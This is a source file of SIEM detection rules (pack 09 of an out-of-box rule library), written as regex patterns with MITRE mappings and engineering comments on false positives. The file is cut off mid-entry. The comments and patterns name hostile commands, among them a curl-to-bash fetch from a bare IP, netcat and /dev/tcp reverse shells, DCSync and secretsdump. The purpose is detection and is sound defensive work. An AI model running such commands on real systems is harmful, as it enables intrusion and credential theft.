/**
 * ExSIEM Out-of-Box Rules — pack 09 of 14.
 *
 * MECHANICALLY SPLIT from server/outOfBoxRules.ts: every entry below is
 * byte-verbatim from the original OUT_OF_BOX_RULES array. Order is
 * load-bearing — resolveRuleLibrary merges duplicate names by FIRST-SEEN
 * order across the concatenated packs — so do not reorder entries or packs.
 * The packs are concatenated, in numeric order, in server/outOfBoxRules.ts.
 */
import type { SeedRule } from "./types";

export const RULES_PACK09: SeedRule[] = [
  // ── Final Batch - Miscellaneous Advanced Detection ────────────────────────
  // "Typosquatted Internal Domain Resolution" was WITHDRAWN here, and the reason is a
  // capability rather than a pattern. Its five chains wanted the record to say
  // `typosquat`, `lookalike` or `similar` — a resolver writes the name that was queried
  // and nothing else — but no rewrite exists either, because the finding is a STRING
  // DISTANCE between the queried name and the domains this business actually uses, and
  // this product holds no list of those domains. Measured, a real query for
  // `corp-example.com` next to a tenant whose domain is `corp.example` reached nothing,
  // and could not have: nothing in the record, or in the product, knows which of the
  // two is ours.
  //
  // Stated as a named gap rather than papered over: an asset or domain inventory —
  // which the product would also need for `AWS Elastic IP Reassigned to Unknown
  // Instance`, withdrawn in 2.1377.0 for the same want — is the missing piece. Until
  // it exists, the half that IS observable is a punycode host asking for a password,
  // which `Someone Reached a Sign-In Page on a Punycode Domain` now reads.
  // Declared in RETIRED_RULE_NAMES.
  {
    name: "Threat Actor Reconnaissance via Job Postings",
    description: "Detects correlation between technical job postings and subsequent targeted attacks on posted technologies.",
    ruleType: "pattern_match",
    conditions: [
      { field: "message", operator: "regex", value: "(?i)(job.*posting.*tech.*stack.*targeted.*attack|OSINT.*job.*posting.*exploit.*tech|LinkedIn.*job.*technology.*probe|job.*board.*recon.*tech.*attack|career.*page.*tech.*fingerprint)" },
    ],
    ruleLogic: { threshold: 1 },
    timeWindowMinutes: 60,
    outputSeverity: "low",
    outputCategory: "Reconnaissance",
    alertTitle: "Job Posting Tech Stack Targeted in Attack",
    mitreTactics: ["TA0043"],
    mitreTechniqueIds: ["T1591"],
  },
  {
    name: "Webhook Configuration Abused for Data Exfiltration",
    description: "Detects application webhooks being modified to send data to attacker-controlled endpoints.",
    ruleType: "pattern_match",
    conditions: [
      { field: "message", operator: "regex", value: "(?i)(webhook.*config.*exfil|webhook.*endpoint.*attacker.*control|webhook.*redirect.*C2|application.*webhook.*modified.*suspicious|webhook.*data.*exfil.*endpoint)" },
    ],
    ruleLogic: { threshold: 1 },
    timeWindowMinutes: 5,
    outputSeverity: "high",
    outputCategory: "Exfiltration",
    alertTitle: "Application Webhook Modified for Data Exfiltration",
    mitreTactics: ["TA0010"],
    mitreTechniqueIds: ["T1567"],
  },
  {
    name: "Anomalous OAuth Token Refresh Rate",
    description: "Detects excessive OAuth token refresh indicating token theft or automated abuse.",
    ruleType: "threshold",
    conditions: [
      // A rate rule has to match ONE refresh or the counter never sees an
      // event, and the old pattern described the rate instead.
      // grant_type=refresh_token is the literal form parameter in the OAuth
      // spec, so it is what a token endpoint logs. Distinct from 'OAuth Token
      // Abuse - Refresh Token Reuse', which is PROVEN and reads a token being
      // replayed AFTER revocation -- one is volume, the other is a token used
      // twice.
      { field: "message", operator: "regex", value: "(?i)(grant_type[\\s:=\"']{1,4}refresh_token|\\brefresh_token\\b[^\\n]{0,40}(?:grant|exchang|redeem)|/oauth2?/(?:v2\\.0/)?token\\b[^\\n]{0,80}refresh|(?:token[\\s_-]?refresh|refreshToken)[^\\n]{0,30}(?:success|issued|granted)|RefreshTokenIssued)" },
    ],
    ruleLogic: { threshold: 20, groupBy: "user" },
    timeWindowMinutes: 10,
    outputSeverity: "medium",
    outputCategory: "Credential Access",
    alertTitle: "Anomalous OAuth Token Refresh Rate",
    mitreTactics: ["TA0006"],
    mitreTechniqueIds: ["T1550.001"],
  },
  {
    name: "Insecure Kubernetes Dashboard Exposed",
    description: "Detects access to Kubernetes Dashboard exposed without authentication.",
    ruleType: "pattern_match",
    conditions: [
      // Rewritten on real evidence. The dashboard does not report its own exposure. The
      // observables are the flags that remove its login (--enable-skip-login,
      // --disable-settings-authorizer), a Service that publishes it outside the
      // cluster, and system:anonymous being bound to anything -- which is how the
      // 2018 Tesla cryptomining compromise started.
      { field: "message", operator: "regex", value: "(?i)(--enable-skip-login|--disable-settings-authorizer|kubernetes-dashboard[^\\n]{0,140}(\\\"?type\\\"?[\\s:=\\\"]{1,4}(LoadBalancer|NodePort)|nodePort|externalIPs)|(kubernetes|k8s)[\\s_-]?dashboard[^\\n]{0,60}(anonymous|unauthenticated|skip[\\s_-]?login|no[\\s_-]?auth|publicly)|system:anonymous[^\\n]{0,90}(cluster-admin|kubernetes-dashboard|system:masters))" },
    ],
    ruleLogic: { threshold: 1 },
    timeWindowMinutes: 5,
    outputSeverity: "critical",
    outputCategory: "Initial Access",
    alertTitle: "Unauthenticated Kubernetes Dashboard Exposed",
    mitreTactics: ["TA0001"],
    mitreTechniqueIds: ["T1190"],
  },
  {
    name: "Sensitive Environment Variable in Container Logs",
    description: "Detects sensitive environment variables (API keys, passwords) appearing in container logs.",
    ruleType: "pattern_match",
    conditions: [
      { field: "message", operator: "regex", value: "(?i)(container[^\\n]{0,100}log[^\\n]{0,100}API_KEY|container[^\\n]{0,100}log[^\\n]{0,100}DATABASE_PASSWORD|docker[^\\n]{0,100}log[^\\n]{0,100}secret[^\\n]{0,100}env|container[^\\n]{0,100}stdout[^\\n]{0,100}password[^\\n]{0,100}leak|pod[^\\n]{0,100}log[^\\n]{0,100}credential[^\\n]{0,100}leak)" },
    ],
    ruleLogic: { threshold: 1 },
    timeWindowMinutes: 5,
    outputSeverity: "high",
    outputCategory: "Credential Access",
    alertTitle: "Sensitive Environment Variable Leaked in Container Logs",
    mitreTactics: ["TA0006"],
    mitreTechniqueIds: ["T1552.001"],
  },
  {
    name: "Cross-Tenant Data Access in Multi-Tenant Application",
    description: "Detects cross-tenant data access in multi-tenant SaaS or platform applications.",
    ruleType: "pattern_match",
    conditions: [
      // Rewritten on real evidence. A multi-tenant application that catches this writes
      // the comparison it failed -- the tenant on the session against the tenant on
      // the resource -- or its database refuses the row and names row-level security.
      // Neither of those is the sentence "cross tenant data access".
      { field: "message", operator: "regex", value: "(?i)((tenant|org(ani[sz]ation)?|customer)[\\s_-]?id[^\\n]{0,40}mismatch|cross[\\s_-]?tenant[^\\n]{0,40}(access|read|query|leak|violation)|(session|token)[\\s_-]?tenant[^\\n]{0,40}(!=|does not match|differs)|(IDOR|insecure[\\s_-]?direct[\\s_-]?object)[^\\n]{0,40}(tenant|org)|row[\\s_-]?level[\\s_-]?security[^\\n]{0,40}(bypass|disabled|violation|denied))" },
    ],
    ruleLogic: { threshold: 1 },
    timeWindowMinutes: 5,
    outputSeverity: "critical",
    outputCategory: "Collection",
    alertTitle: "Cross-Tenant Data Access - Tenant Isolation Breach",
    mitreTactics: ["TA0009"],
    mitreTechniqueIds: ["T1213"],
  },
  {
    name: "Privileged Access Workstation Policy Bypass",
    description: "Detects attempts to use a Privileged Access Workstation (PAW) for non-privileged tasks.",
    ruleType: "pattern_match",
    conditions: [
      { field: "message", operator: "regex", value: "(?i)(PAW.*policy.*bypass|Privileged.*Access.*Workstation.*violation|PAW.*non-privileged.*task|admin.*workstation.*policy.*violate|PAW.*internet.*browse.*policy.*breach)" },
    ],
    ruleLogic: { threshold: 1 },
    timeWindowMinutes: 5,
    outputSeverity: "medium",
    outputCategory: "Policy Violation",
    alertTitle: "Privileged Access Workstation Policy Violation",
    mitreTactics: ["TA0003"],
    mitreTechniqueIds: ["T1078.002"],
  },
  {
    name: "DNS Sinkholing Evasion Detected",
    description: "Detects malware attempting to detect or evade DNS sinkholing.",
    ruleType: "pattern_match",
    conditions: [
      { field: "message", operator: "regex", value: "(?i)(DNS.*sinkhole.*evasion|malware.*sinkhole.*detect.*bypass|C2.*sinkhole.*alternate.*connect|sinkhole.*IP.*detect.*change.*C2|DNS.*poison.*sinkhole.*bypass)" },
    ],
    ruleLogic: { threshold: 1 },
    timeWindowMinutes: 5,
    outputSeverity: "high",
    outputCategory: "Command and Control",
    alertTitle: "DNS Sinkholing Evasion Technique Detected",
    mitreTactics: ["TA0011"],
    mitreTechniqueIds: ["T1568"],
  },
  {
    name: "Security Certificate Transparency Abuse",
    description: "Detects abuse of Certificate Transparency logs for subdomain enumeration.",
    ruleType: "pattern_match",
    conditions: [
      { field: "message", operator: "regex", value: "(?i)(CT.*log.*subdomain.*enum|certificate.*transparency.*recon|crt\\.sh.*subdomain.*attack|CT.*log.*target.*enumerate|certificate.*transparency.*abuse)" },
    ],
    ruleLogic: { threshold: 1 },
    timeWindowMinutes: 60,
    outputSeverity: "low",
    outputCategory: "Reconnaissance",
    alertTitle: "Certificate Transparency Log Subdomain Enumeration",
    mitreTactics: ["TA0043"],
    mitreTechniqueIds: ["T1596.001"],
  },
  {
    name: "Active Threat Hunt - Suspicious PowerShell History",
    description: "A process read or copied PowerShell's saved command history (PSReadLine's ConsoleHost_history.txt). The file holds every command an administrator typed — including passwords passed on the command line — and reading it is a routine first step after gaining a foothold. PowerShell itself only appends to the file; this fires on a command line that opens it or asks where it is.",
    ruleType: "pattern_match",
    conditions: [
      { field: "message", operator: "regex", value: "(?i)(\\b(?:type|cat|more|gc|get-content|copy|xcopy|robocopy|findstr|select-string|sls)\\b[^\\n]{0,200}ConsoleHost_history\\.txt|\\(Get-PSReadLineOption\\)\\.HistorySavePath)" },
    ],
    ruleLogic: { threshold: 1 },
    timeWindowMinutes: 5,
    outputSeverity: "high",
    outputCategory: "Discovery",
    alertTitle: "PowerShell Command History Was Read",
    mitreTactics: ["TA0007"],
    mitreTechniqueIds: ["T1059.001"],
  },
  {
    name: "Process Memory Scanning for Credentials",
    description: "Detects tools scanning process memory to extract credentials from running applications.",
    ruleType: "pattern_match",
    conditions: [
      // Rewritten on real evidence. Reading another process's memory is one API call and
      // an ordinary one; what makes it credential scanning is doing it ACROSS many
      // processes, or against a target chosen for what it holds. EDR telemetry says
      // which, and /proc/<pid>/mem is the same act on Linux.
      { field: "message", operator: "regex", value: "(?i)((ReadProcessMemory|NtReadVirtualMemory|process_vm_readv|\\/proc\\/[0-9]+\\/mem)[^\\n]{0,90}(scan|sweep|search|harvest|enumerat|multiple[\\s_-]?process|credential|password|\\bsecret\\b)|(memory|\\bRAM\\b)[\\s_-]?(scan|scrap|sweep)[^\\n]{0,50}(credential|password|token|\\bsecret\\b)|MiniDumpWriteDump[^\\n]{0,80}(multiple|all[\\s_-]?process|enumerat))" },
    ],
    ruleLogic: { threshold: 1 },
    timeWindowMinutes: 5,
    outputSeverity: "critical",
    outputCategory: "Credential Access",
    alertTitle: "Process Memory Credential Scanning Detected",
    mitreTactics: ["TA0006"],
    mitreTechniqueIds: ["T1003"],
  },

  // ── 1000-Rule Milestone Batch ─────────────────────────────────────────────
  {
    name: "Windows Subsystem for Linux Abuse",
    description: "Detects misuse of Windows Subsystem for Linux to bypass security controls.",
    ruleType: "pattern_match",
    conditions: [
      { field: "message", operator: "regex", value: "(?i)(\\bWSL\\b.*security.*bypass|wsl\\.exe.*malicious|\\bwsl\\b.*bash.*exec.*suspicious|Windows.*Subsystem.*Linux.*abuse|\\bwsl\\b.*curl.*wget.*download|\\\\wsl\\.exe[^\\n]{0,300}cmd=[^\\n]{0,200}(?:\\bcurl\\b|\\bwget\\b|/dev/tcp/|\\bnc\\b|python[23]? -c|base64 -d))" },
    ],
    ruleLogic: { threshold: 1 },
    timeWindowMinutes: 5,
    outputSeverity: "medium",
    outputCategory: "Defense Evasion",
    alertTitle: "Windows Subsystem for Linux (WSL) Security Bypass",
    mitreTactics: ["TA0005"],
    mitreTechniqueIds: ["T1202"],
  },
  {
    name: "Clipboard Hijacking for Cryptocurrency Address Swap",
    description: "Detects clipboard hijacking malware replacing cryptocurrency wallet addresses.",
    ruleType: "pattern_match",
    conditions: [
      { field: "message", operator: "regex", value: "(?i)(clipboard.*hijack.*crypto.*address|clipbanker.*detect|clipboard.*wallet.*address.*replace|crypto.*clipper.*malware|clipboard.*bitcoin.*address.*swap)" },
    ],
    ruleLogic: { threshold: 1 },
    timeWindowMinutes: 5,
    outputSeverity: "high",
    outputCategory: "Impact",
    alertTitle: "Clipboard Hijacking Cryptocurrency Address Swap",
    mitreTactics: ["TA0040"],
    mitreTechniqueIds: ["T1115"],
  },
  {
    name: "Active Directory Replication to Non-DC",
    description: "Detects domain replication being initiated from non-domain-controller hosts.",
    ruleType: "pattern_match",
    conditions: [
      // Absorbs "Domain Controller Replication Anomaly", a prose chain over
      // ground this rule and DCSync Attack already hold between them -- both
      // carry the control-access-right GUID
      // 1131f6aa-9c07-11d1-f79f-00c04fc2dcd2, which is the fact of the matter
      // and not a description of it. One branch of the retired rule had no
      // home: a replication request from an unexpected or unknown partner,
      // which is the same event seen from the directory's side rather than the
      // attacker's. Folding it in exposed the opposite problem in the branch
      // beside it -- `DRSUAPI .* replica` fired on two domain controllers
      // replicating normally, which is what domain controllers do all day.
      // DRSUAPI now has to arrive with GetNCChanges or with the word that says
      // the peer was not a DC.
      { field: "message", operator: "regex", value: "(?i)(1131f6a[ad]-9c07-11d1-f79f-00c04fc2dcd2|89e95b76-444d-4c62-991a-0facbeda640c|lsadump::dcsync|\\bdcsync\\b|\\bsecretsdump|DRSGetNCChanges|Get-ADReplAccount|DRSUAPI[^\\n]{0,40}(GetNCChanges|unexpected|unauthori[sz]|rogue|non-?DC)|replicat\\w{0,6}[^\\n]{0,50}(non-?DC\\b|workstation|member[\\s_-]?server|non[\\s_-]?domain[\\s_-]?controller)|replicat\\w{0,6}[^\\n]{0,40}(unexpected|unknown|unauthori[sz]ed|rogue)[^\\n]{0,20}(partner|source|peer|host))" },
      // NOT an ACL change. The GUID branch above matches the replication
      // extended right wherever it appears, and a 5136 directory-service ACL
      // write names that GUID too — so granting DCSync rights read as
      // "replication from a non-DC", and so did REMOVING them. A security team
      // cleaning up the backdoor raised a critical alert saying replication had
      // happened, which is the rules:healthy failure class: a rule firing on
      // the state it exists to protect.
      //
      // The grant is a real and separate event, and
      // "Active Directory Domain Object ACL Backdoored" owns it now — including
      // the direction, which this rule could never have told apart.
      { field: "message", operator: "not_regex", value: "(?i)(nTSecurityDescriptor|\\b5136\\b)" },
    ],
    ruleLogic: { threshold: 1 },
    timeWindowMinutes: 5,
    outputSeverity: "critical",
    outputCategory: "Credential Access",
    alertTitle: "AD Replication Initiated from Non-Domain-Controller",
    mitreTactics: ["TA0006"],
    mitreTechniqueIds: ["T1003.006"],
  },
  {
    name: "A Script Was Downloaded and Piped Straight Into a Shell",
    description: "A script fetched with curl, wget or fetch and piped directly into a shell, from a source that is not trustworthy on its face: plain HTTP, or an IP address with no name at all. Nothing is written to disk, so there is no file for an antivirus scanner to look at. This is how a Linux server is most often taken over in practice. The same shape over HTTPS to a named domain is how Docker, rustup and nvm are installed, and is deliberately NOT read here.",
    ruleType: "pattern_match",
    conditions: [
      // MEASURED AS A GAP, not assumed. `curl -s http://203.0.113.9/p.sh | bash` was
      // probed against the whole library and reached NOTHING, and a search of every
      // rule pattern mentioning curl, wget or a pipe-to-shell confirmed why: the
      // download-cradle rules are all PowerShell, the curl rule next door is about
      // outbound UPLOAD, and the only other pipe-to-shell reader is scoped inside a
      // crontab line. For the commonest way a Linux box gets owned there was no rule.
      //
      // Written as a NEW rule rather than a branch on an existing one because nothing
      // owned the ground — the opposite of last release, where a rule written for the
      // application-permission form was deleted once `Service Principal / App
      // Registration Abuse` turned out to cover it already.
      { field: "message", operator: "regex", value: "(?i)\\b(?:curl|wget|fetch)\\b[^\\n]{0,160}\\|[^\\n]{0,20}\\b(?:ba|z|k|da)?sh\\b" },
      // THE SOURCE IS THE DISCRIMINATOR, and it is what keeps this from being an alert
      // cannon. `curl -fsSL https://get.docker.com | sh` is the documented way to
      // install Docker, and rustup and nvm say the same thing; an administrator doing
      // that is not a finding, however much one might wish otherwise. Plain HTTP means
      // anyone on the path chooses what runs, and a bare IP address means no name was
      // ever registered — neither is a thing a vendor's install page tells you to do.
      { field: "message", operator: "regex", value: "(?i)(?:http://|https?://\\d{1,3}\\.\\d{1,3}\\.\\d{1,3}\\.\\d{1,3})" },
    ],
    ruleLogic: { threshold: 1 },
    timeWindowMinutes: 5,
    outputSeverity: "high",
    outputCategory: "Execution",
    alertTitle: "A Downloaded Script Ran Without Touching Disk",
    mitreTactics: ["TA0002"],
    mitreTechniqueIds: ["T1059.004"],
  },
  {
    name: "Reverse Shell via Netcat",
    description: "Detects reverse shell establishment using netcat or its variants.",
    ruleType: "pattern_match",
    conditions: [
      // Rewritten on real evidence. A reverse shell is a COMMAND LINE, and process
      // telemetry records it verbatim -- nc with -e, bash redirecting a session into
      // /dev/tcp, or the mkfifo pipe trick used where netcat was built without -e.
      // The interpreter one-liners are here too, because a socket followed by dup2
      // is the same shell in another language.
      { field: "message", operator: "regex", value: "(?i)((\\bnc\\b|\\bncat\\b|netcat|busybox\\s+nc\\b)[^\\n]{0,60}(-e\\s{0,2}\\/bin\\/(sh|bash)|--exec|-c\\s{0,2}\\/bin\\/(sh|bash))|\\/dev\\/tcp\\/[0-9]{1,3}\\.[0-9]{1,3}\\.[0-9]{1,3}\\.[0-9]{1,3}\\/[0-9]{2,5}|bash[^\\n]{0,20}-i[^\\n]{0,30}>&[^\\n]{0,20}\\/dev\\/(tcp|udp)|mkfifo[^\\n]{0,60}(\\bnc\\b|netcat)|(python[0-9]?|perl|ruby)[^\\n]{0,90}socket[^\\n]{0,90}(dup2|exec[lv]))" },
    ],
    ruleLogic: { threshold: 1 },
    timeWindowMinutes: 5,
    outputSeverity: "critical",
    outputCategory: "Execution",
    alertTitle: "Reverse Shell via Netcat Detected",
    mitreTactics: ["TA0002"],
    mitreTechniqueIds: ["T1059.004"],
  },
  {
    name: "Office VBA Macro Runs External Command",
    description: "Detects Office VBA macros executing external shell commands via WScript or Shell.",
    ruleType: "pattern_match",
    conditions: [
      // Rewritten on real evidence. The observable is LINEAGE: an Office application as
      // the PARENT of a script host, which Sysmon writes on every process create.
      // Both directions are matched because vendors put parent and child in either
      // order, and the macro entry points are added for the case where script-block
      // logging catches the document instead of the child.
      { field: "message", operator: "regex", value: "(?i)((WINWORD|EXCEL|POWERPNT|MSPUB|MSACCESS|VISIO)\\.EXE[^\\n]{0,120}(spawn|child|->|created process|CommandLine)[^\\n]{0,60}(cmd\\.exe|powershell|wscript|cscript|mshta|rundll32|regsvr32|certutil)|(cmd\\.exe|powershell|wscript|cscript|mshta|rundll32|regsvr32)[^\\n]{0,120}(ParentImage|parent)[^\\n]{0,50}(WINWORD|EXCEL|POWERPNT|MSPUB|MSACCESS)\\.EXE|(Auto_?Open|Document_Open|Workbook_Open)[^\\n]{0,60}(\\bShell\\b|CreateObject|WScript))" },
    ],
    ruleLogic: { threshold: 1 },
    timeWindowMinutes: 5,
    outputSeverity: "critical",
    outputCategory: "Execution",
    alertTitle: "Office VBA Macro Executing External Shell Command",
    mitreTactics: ["TA0002"],
    mitreTechniqueIds: ["T1137.001"],
  },
  {
    name: "Persistence via Netlogon Script",
    description: "Detects modification of Netlogon scripts for domain-wide persistence.",
    ruleType: "pattern_match",
    conditions: [
      // Rewritten, and absorbs "Logon Scripts via Group Policy" -- two rules
      // for one mechanism, because a Group Policy logon script IS a file in
      // SYSVOL and there is no second place it lives. Both were `.*` chains.
      // What a file-audit or EDR record actually carries is the path, so the
      // path is the rule: anything written under the domain's SYSVOL or
      // NETLOGON share with a script extension, plus the GPO machinery around
      // it -- scripts.ini and psscripts.ini are the files Group Policy writes
      // to point at the script, and a change to one of those is the persistence
      // being installed even when the script itself was staged earlier. A logon
      // script runs on every workstation in scope, with the user's rights, at
      // every logon.
      { field: "message", operator: "regex", value: "(?i)((sysvol|netlogon)[^\\n]{0,90}\\.(bat|cmd|vbs|js|ps1|wsf|hta|exe|dll|lnk)\\b|\\\\(scripts|psscripts)\\.ini\\b|(scripts|psscripts)\\.ini[^\\n]{0,40}(modif|writ|creat|chang)|(logon|logoff|startup|shutdown)[\\s_-]?script[^\\n]{0,44}(added|creat|modif|replac|new entry|persist|malicious|unauthori[sz]ed)|(GPO|group[\\s_-]?policy)[^\\n]{0,40}script[^\\n]{0,40}(add|modif|chang|creat))" },
    ],
    ruleLogic: { threshold: 1 },
    timeWindowMinutes: 5,
    outputSeverity: "critical",
    outputCategory: "Persistence",
    alertTitle: "Netlogon Script Modified for Domain-Wide Persistence",
    mitreTactics: ["TA0003"],
    mitreTechniqueIds: ["T1037.003"],
  },
  {
    name: "WDigest Authentication Enabled",
    description: "Detects re-enabling of WDigest authentication to allow cleartext credential harvesting.",
    ruleType: "pattern_match",
    conditions: [
      // THIS RULE WAS FIRING ON THE HARDENING. The branch `HKLM.*WDigest.*
      // UseLogonCredential` tested the registry PATH and never the value, and the
      // value is the whole finding: 1 puts cleartext passwords back in LSASS memory,
      // 0 is Microsoft's own recommended setting and what every hardening baseline
      // and GPO deploys. Measured on the two real Sysmon records, which differ by one
      // character:
      //
      //   TargetObject: …\SecurityProviders\WDigest\UseLogonCredential
      //     Details: DWORD (0x00000001)   → the attack          (fired, correctly)
      //     Details: DWORD (0x00000000)   → the remediation     (fired, WRONGLY)
      //
      // So a shop that had done the right thing raised a CRITICAL named "WDigest
      // Authentication Enabled" on every machine the baseline touched, and the
      // responder's first question — is cleartext on or off — was the one fact the
      // alert had thrown away. Every branch now carries the value, in the spellings
      // reg.exe, Sysmon, PowerShell and auditpol write it.
      { field: "message", operator: "regex", value: "(?i)(UseLogonCredential[^\\n]{0,40}(0x0{1,7}1\\b|DWORD\\s*\\(0x0{0,7}1\\)|[=:]\\s*1\\b|/d\\s+1\\b|\\bvalue\\s*1\\b|\\s1$)|WDigest[^\\n]{0,60}(enabl|cleartext|plaintext)|WDigest[^\\n]{0,40}UseLogonCredential[^\\n]{0,40}\\b1\\b)" },
      // And the record that says it is being turned OFF is excluded outright, because
      // a hardening run writes the key, the word WDigest and the word
      // UseLogonCredential exactly as an attack does.
      //
      // The TRANSITION clause is what this not_regex is really for, and the mutation
      // pass is what showed it: with the value now required on the positive side,
      // every `0x00000000` record was already quiet, so deleting this line changed
      // nothing and the gate stayed green. The record it alone can stop is a GPO or
      // compliance report that NAMES the old value while writing the new one —
      // `WDigest\UseLogonCredential set from 1 to 0 by baseline GPO` — where the 1
      // satisfies the positive and the change is the hardening.
      { field: "message", operator: "not_regex", value: "(?i)(UseLogonCredential[^\\n]{0,40}(0x0{2,8}\\b|DWORD\\s*\\(0x?0{1,8}\\)|[=:]\\s*0\\b|/d\\s+0\\b|\\bvalue\\s*0\\b)|WDigest[^\\n]{0,40}(disabl|remov|harden|baseline[\\s_-]?appli)|deletevalue[^\\n]{0,40}UseLogonCredential|\\b1\\s*(?:->|to|=>)\\s*0\\b|from\\s+1\\s+to\\s+0\\b|\\bharden)" },
    ],
    ruleLogic: { threshold: 1 },
    timeWindowMinutes: 5,
    outputSeverity: "critical",
    outputCategory: "Credential Access",
    alertTitle: "WDigest Authentication Re-Enabled for Cleartext Credential Capture",
    mitreTactics: ["TA0006"],
    mitreTechniqueIds: ["T1112"],
  },
  {
    name: "AppLocker/WDAC Policy Bypass",
    description: "Detects techniques used to bypass application whitelisting controls.",
    ruleType: "pattern_match",
    conditions: [
      // Every branch of this rule needed the log to state a CONCLUSION —
      // `.*unauthorized`, `.*anomaly`, `.*detect`, `.*exploit`. No device on
      // this protocol describes its own traffic that way, so the rule could
      // not fire on a real estate however the attack went. The reachability
      // audit passed it because a record built from the rule's own conditions
      // contains the verdict word — that is the gap a per-BRANCH sweep closes
      // and a whole-rule one does not.
      //
      // The verdict branches STAY: a product that genuinely does say this is
      // real evidence. What is added is what the protocol actually puts on the
      // wire, so the rule no longer depends on somebody else's conclusion.
      { field: "message", operator: "regex", value: "(?i)((?:^|Event\\s?ID\\D{0,4})(8003|8004|8006|8007|3076|3077)\\b[^\\n]{0,120}(AppLocker|Code\\s?Integrity|policy)|AppLocker[^\\n]{0,40}(was (not )?allowed to run|prevented from running|bypass)|Code Integrity determined[^\\n]{0,60}(not meet|blocked)|WDAC[^\\n]{0,24}(policy[^\\n]{0,20}bypass|blocked)|(application[\\s_-]?(whitelist|control)|allow[\\s_-]?list)[^\\n]{0,20}bypass)" },
    ],
    ruleLogic: { threshold: 1 },
    timeWindowMinutes: 5,
    outputSeverity: "high",
    outputCategory: "Defense Evasion",
    alertTitle: "Application Whitelisting (AppLocker/WDAC) Bypass",
    mitreTactics: ["TA0005"],
    mitreTechniqueIds: ["T1218"],
  },
  // WITHDRAWN: "Azure AD Password Spray via REST API". Two reasons, both
  // measured. Its five branches wanted the log to have reached the conclusion —
  // `AzureAD.*REST.*password.*spray`, `Microsoft.*online.*password.*spray` —
  // and Entra writes a userPrincipalName and an error code. Five real failure
  // records were probed against the whole library: it fired on none of them,
  // while `Password Spray - Failed Logins to Multiple Accounts` fired on all
  // five at CRITICAL, counting distinct users from one address exactly as this
  // rule intended to.
  //
  // And it could not have fired anyway. `uniqueField: "target_user"` resolves
  // only through `user.target.name`, which an Entra sign-in does not populate —
  // the subject IS the target — so the distinct count was zero on every
  // candidate no matter how wide the spray. That is the second rule found this
  // way in three releases; a uniqueField is the one piece of rule logic that
  // fails completely silently.
  {
    name: "AWS CloudFormation Stack Modification",
    description: "Detects unauthorized modifications to CloudFormation stacks that could affect infrastructure.",
    ruleType: "pattern_match",
    conditions: [
      { field: "message", operator: "regex", value: "(?i)(CloudFormation.*stack.*modify.*unauth|UpdateStack.*unauthori[sz]ed|CloudFormation.*template.*tamper|CFN.*stack.*delete.*unauth|CloudFormation.*rollback.*disabled|(?:UpdateStack|DeleteStack|ExecuteChangeSet|SetStackPolicy) by arn:aws:iam::\\d{12}:user/[^\\n]{1,120}service=cloudformation\\.amazonaws\\.com)" },
    ],
    ruleLogic: { threshold: 1 },
    timeWindowMinutes: 5,
    outputSeverity: "high",
    outputCategory: "Impact",
    alertTitle: "AWS CloudFormation Stack Unauthorized Modification",
    mitreTactics: ["TA0040"],
    mitreTechniqueIds: ["T1565.001"],
  },
  {
    name: "Suspicious Execution from Recycle Bin",
    description: "Detects executables being run directly from the Windows Recycle Bin directory.",
    ruleType: "pattern_match",
    conditions: [
      { field: "message", operator: "regex", value: "(?i)(exec.*\\$Recycle\\.Bin|process.*RECYCLER.*run|binary.*recycle.*bin.*execute|process.*run.*\\\\Recycled\\\\|malware.*recycle.*bin.*exec|Process Create: [a-z]:\\\\\\$recycle\\.bin\\\\[^\\n]{1,200}\\.(?:exe|dll|scr|com|bat|ps1)\\b)" },
    ],
    ruleLogic: { threshold: 1 },
    timeWindowMinutes: 5,
    outputSeverity: "high",
    outputCategory: "Execution",
    alertTitle: "Binary Executed from Windows Recycle Bin",
    mitreTactics: ["TA0002"],
    mitreTechniqueIds: ["T1204.002"],
  },
  {
    name: "GIT Repository Secret Committed Despite Hook",
    description: "Detects secrets committed to git repos that bypassed pre-commit hook controls.",
    ruleType: "pattern_match",
    conditions: [
      { field: "message", operator: "regex", value: "(?i)(git.*commit.*secret.*bypass.*hook|pre-commit.*hook.*bypass.*secret|git.*push.*credential.*pre-commit.*fail|secret.*bypass.*pre-commit.*detect|git.*hook.*secret.*commit.*despite)" },
    ],
    ruleLogic: { threshold: 1 },
    timeWindowMinutes: 5,
    outputSeverity: "high",
    outputCategory: "Credential Access",
    alertTitle: "Secret Committed to Git Despite Pre-commit Hook",
    mitreTactics: ["TA0006"],
    mitreTechniqueIds: ["T1552.001"],
  },
  {
    name: "CSRF Token Predictability Exploitation",
    description: "Detects exploitation of predictable CSRF tokens in web applications.",
    ruleType: "pattern_match",
    conditions: [
      { field: "message", operator: "regex", value: "(?i)(CSRF.*token.*predict.*exploit|predictable.*CSRF.*token.*use|CSRF.*sequential.*token.*forge|anti-CSRF.*token.*weak.*exploit|CSRF.*token.*enumeration)" },
    ],
    ruleLogic: { threshold: 3, groupBy: "src_ip" },
    timeWindowMinutes: 10,
    outputSeverity: "medium",
    outputCategory: "Intrusion",
    alertTitle: "Predictable CSRF Token Exploitation Detected",
    mitreTactics: ["TA0001"],
    mitreTechniqueIds: ["T1185"],
  },
  {
    name: "Service Mesh mTLS Certificate Bypass",
    description: "Detects bypass of mutual TLS authentication in service mesh environments.",
    ruleType: "pattern_match",
    conditions: [
      // REWRITTEN ONTO WHAT THE RECORD SAYS. Istio states the PeerAuthentication mode going from STRICT to PERMISSIVE, which IS the bypass. THE DIRECTION IS PART OF THE FINDING: the first
      // draft read PERMISSIVE anywhere near the mode, so `from PERMISSIVE to STRICT` —
      // which is the remediation — alerted too. `to` must precede the value.
      { field: "message", operator: "regex", value: "(?i)(service[^\\n]{0,20}mesh[^\\n]{0,20}mTLS[^\\n]{0,20}bypass|Istio[^\\n]{0,20}mTLS[^\\n]{0,20}evade|Linkerd[^\\n]{0,30}mutual[^\\n]{0,20}TLS[^\\n]{0,20}bypass|PeerAuthentication[^\\n]{0,80}to[\\s\\\"']{0,3}PERMISSIVE|\\bmtls\\b[^\\n]{0,30}mode[^\\n]{0,24}to[\\s\\\"']{0,3}(?:PERMISSIVE|DISABLE))" },
    ],
    ruleLogic: { threshold: 1 },
    timeWindowMinutes: 5,
    outputSeverity: "high",
    outputCategory: "Defense Evasion",
    alertTitle: "Service Mesh mTLS Authentication Bypass",
    mitreTactics: ["TA0005"],
    mitreTechniqueIds: ["T1553.004"],
  },
  {
    name: "Lateral Movement via MSSQL Linked Servers",
    description: "Detects lateral movement through MSSQL linked server connections.",
    ruleType: "pattern_match",
    conditions: [
